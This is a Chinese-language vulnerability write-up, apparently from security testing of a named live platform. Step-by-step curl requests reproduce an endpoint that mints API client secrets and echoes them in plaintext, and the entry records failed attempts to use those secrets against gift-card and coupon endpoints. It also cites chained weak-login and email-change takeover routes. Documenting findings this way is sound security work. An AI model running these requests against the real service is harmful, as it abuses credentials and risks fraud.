# eXlr8 POST /v1/users/b2b/{userID}/api-secrets —— 铸造 client secret 并在响应体直接回显明文

> 归类说明：源头 vuln_class 为「auth-validate control」；入库枚举无该项，按实际缺陷形态（凭据明文在 HTTP 响应体回显、凭据生命周期控制失效）归入 info-leak。

## 适用面 / 前置
- 服务：eXlr8 平台上游 Go 服务 `platformExlr8`，主机 `{stage|prod}-platform-exlr8.<domain>`（本实例 `https://stage-platform-exlr8.exlr8now.com`）。
- 同族 CRM 主机 `{stage|prod}-platform-<brand>-crm.<domain>` **未注册**该路径（实测 404 | 19B），铸造面只在上游主机。
- 一枚能通过该端点自身鉴权的 Bearer（本实例为 SUPER_ADMIN，payload 含 `dpId="*"` / `cpId="*"` / `role=SUPER_ADMIN`）。取 token 的方法见同族「B2B 登录弱口令 + 2FA TOFU」条目，本条只把 token 当已知前提。
- `{userID}` 段必须是**调用者自己**的 userID；填他人 userID / 真实 dpID 一律 403 | 103B。
- 全程直连：`curl -sk --noproxy '*'`，或 python `http.client` + `ssl` 不校验 + `trust_env=False`。本机 mitmproxy 会改写响应或 TLS 握手失败，是第一假阴性来源。

## 判据（四步，缺一步会误判）
```bash
H=https://stage-platform-exlr8.exlr8now.com
TOK='<SUPER_ADMIN Bearer>'
UID='<调用者自己的 userID>'
```
1) **mux 兜底基线**：`GET $H/v1/zzz-<rand>` → `404 | 19B "404 page not found"`。
2) **handler 真实注册 + 方法限定**：`GET $H/v1/users/b2b/<任意 uuid>/api-secrets` → `405 | 0B`，响应头 `Allow: POST`。只有已注册且方法不符才会 405+Allow；未注册路径是 404|19B，两者不可混判。
3) **鉴权门三档定位**：
   - `POST` 同路径，**无** Authorization → `401 | 111B {"error":"Authentication required","errCode":"UNAUTHORIZED","requestId":...}`
   - 低权（如 DP_ADMIN / DP_ADMIN_WITH_SUB_DP）Bearer → `403 | 103B {"error":"Action not allowed","errCode":"FORBIDDEN"}`
   - SUPER_ADMIN Bearer 打**他人/真实 dpID** → 同样 `403 | 103B`
4) **正判据（明文回显）**：SUPER Bearer 打**自己的 userID**：
```bash
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/$UID/api-secrets" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -H 'storeId: <store-slug>' -H 'Source: website' \
  -d '{"description":"kb-repro-<唯一标记>"}'
# 期望 200 | ~214B
# {"secret":"<44 字符 base64 明文>",
#  "maskedSecret":"$2a$****************************************************YADu",
#  "description":"kb-repro-<唯一标记>",
#  "createdAt":"<RFC3339 纳秒>"}
```
判据要点：响应体里 `secret` 是**可直接使用的 base64 明文**（44 字符），同一响应同时给出 `$2a$` bcrypt 掩码 —— 两者并存，说明「平台只存哈希、明文只在创建时邮件下发一次、无任何可取回接口」的既有设计口径不成立。
（本条目正文不保留实际 secret 值；复现时现铸现用，见「撤回收尾」。）

## 同端点族：allowed-ips 写入并回读（证明真落库）
```bash
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/$UID/allowed-ips" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"allowedips":["203.0.113.7"]}'          # 200 | ~488B，回显整行用户对象
curl -sk --noproxy '*' "$H/v1/users/b2b?limit=200&userId=$UID" \
  -H "Authorization: Bearer $TOK"              # 200 | ~547B
# 回读含 "allowedips":["203.0.113.7"] 与
# "apisecret":{"maskedSecret":"$2a$…YADu","description":"kb-repro-<标记>","createdat":"…"}
```
⇒ secret 与 allowedips 两处写入都真正落库（不是只回显）。

## 影响边界（不可超卖）
- **不是越权**：该端点要高权 Bearer（零凭据 401 | 111、低权 403 | 103），且只能对自己（他人 userID 403 | 103）。价值在「凭据生命周期控制失效」——任何拿到该类 Bearer 的人可以为自己主体重新铸造/轮换 client secret 并当场取走明文，不再依赖邮箱下发（例如经同族「改 email → 开户信临时口令」通道拿到会话的人）。
- **未打通发卡/兑付**：把这枚明文 secret 拿到 incentives 主机 `{stage|prod}-platform-exlr8-incentives.<domain>` 打 `GET /v1/giftCards` 与 `GET /v1/coupons`，`X-Client-Id` 分别取自身 userID、email、两个已知 `allowedThirdPartyClientID`、真实 dpID，`X-Client-Secret` 取该明文 → **10/10 `401 | 104B {"success":false,"errCode":"API_KEY_INVALID","message":"Invalid API key: client credentials not found"}`** ⇒ b2b userID 空间与 incentives merchant clientID 空间不互认。
- **同主机其它面也不提权**：该 secret 作 `X-Client-Id`+`X-Client-Secret` 打 `/v1/products`、`/v1/users/b2b`、`/v1/user-roles` → 全 `403 | 103B`；改用 `X-Api-Key` / Basic 载体 → `401 | 111B`；唯一 200 的 `/v1/stores/<slug>/configs` 零凭据也 200，不算收益。
- CRM 主机同路径 `404 | 19B`（未注册），不要在那儿浪费时间。

## 撤回收尾（重要，操作前先读）
- **没有 DELETE / revoke / rotate 入口**：`GET …/api-secrets` 恒 `405 Allow: POST`；`delete|reset|rotate|revoke` 等子路径全 `404 | 19B`。
- 因此铸造会留下一条带 `description` 的 `apisecret` 行（目录里只显示 `$2a$` 掩码形态）。清不掉，只能再次 POST 覆盖 secret/description；`allowedips` 可用 POST 置空数组覆盖。
- 操作纪律：只用**自持测试账号**、`description` 带唯一标记（便于事后核对）；不要对真实客户账号铸造或轮换。

## 与既有条目的关系
- 读面授权缺失见 `exlr8-stage-users-b2b-dpadmin-cross-tenant-user-directory`（低权 DP_ADMIN 可翻页读全平台用户目录、`apisecret` 只显示 `$2a$` 掩码）。本条补的是**写面**：同一字段存在可铸造端点且返回明文，正好推翻该条「证伪条件 3」里假设的升级方向（但升级路径是写面自铸，不是读面泄露）。
- 这些明文 secret 在 incentives 侧不可用的边界，另见 `exlr8-incentives-oracle-利用边界-jwt不可换client-credentials-104非判定`；本条为其补上「b2b userID 铸造出的 secret 也打不通」的实测。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| TLS 握手失败 / curl 000 | 走了本机 mitmproxy；改 `--noproxy '*'` 或 `http.client` 直连 |
| 404 / 19B | 打到了 CRM 主机，或路径写成 `api-secret`（单数）/ `apikey` 等别名；正确是复数 `api-secrets` 与 `allowed-ips` |
| 405 / 0B | 用了 GET/PUT/DELETE/PATCH；该端点只收 POST（`Allow: POST`） |
| 401 / 111B | 没带 Authorization，或 token 过期/签名域不符 |
| 403 / 103B | `{userID}` 不是调用者自己，或 token 角色不够（低权 DP 一律 403） |
| 200 但 `secret` 为空/缺字段 | 请求体缺 `description`，或该主体已有 secret 被覆盖策略改了；重放带唯一 description 再判 |

## 证伪条件
1. `POST /v1/users/b2b/{他人 userID}/api-secrets` 返回 200 而非 `403 | 103` → 升级为「任意主体 secret 铸造」，需重定级。
2. 该明文 secret 在某条 incentives / CRM 业务路径上返回非 `401 | 104` → 「凭据空间不互认」结论推翻，可追发卡链。
3. 响应中的 `secret` 若经 bcrypt 校验与 `maskedSecret` 匹配（即它只是掩码的另一种表示）→ 明文回显结论推翻（本轮未做该校验，因为拿到的是可直接使用的独立 base64 值）。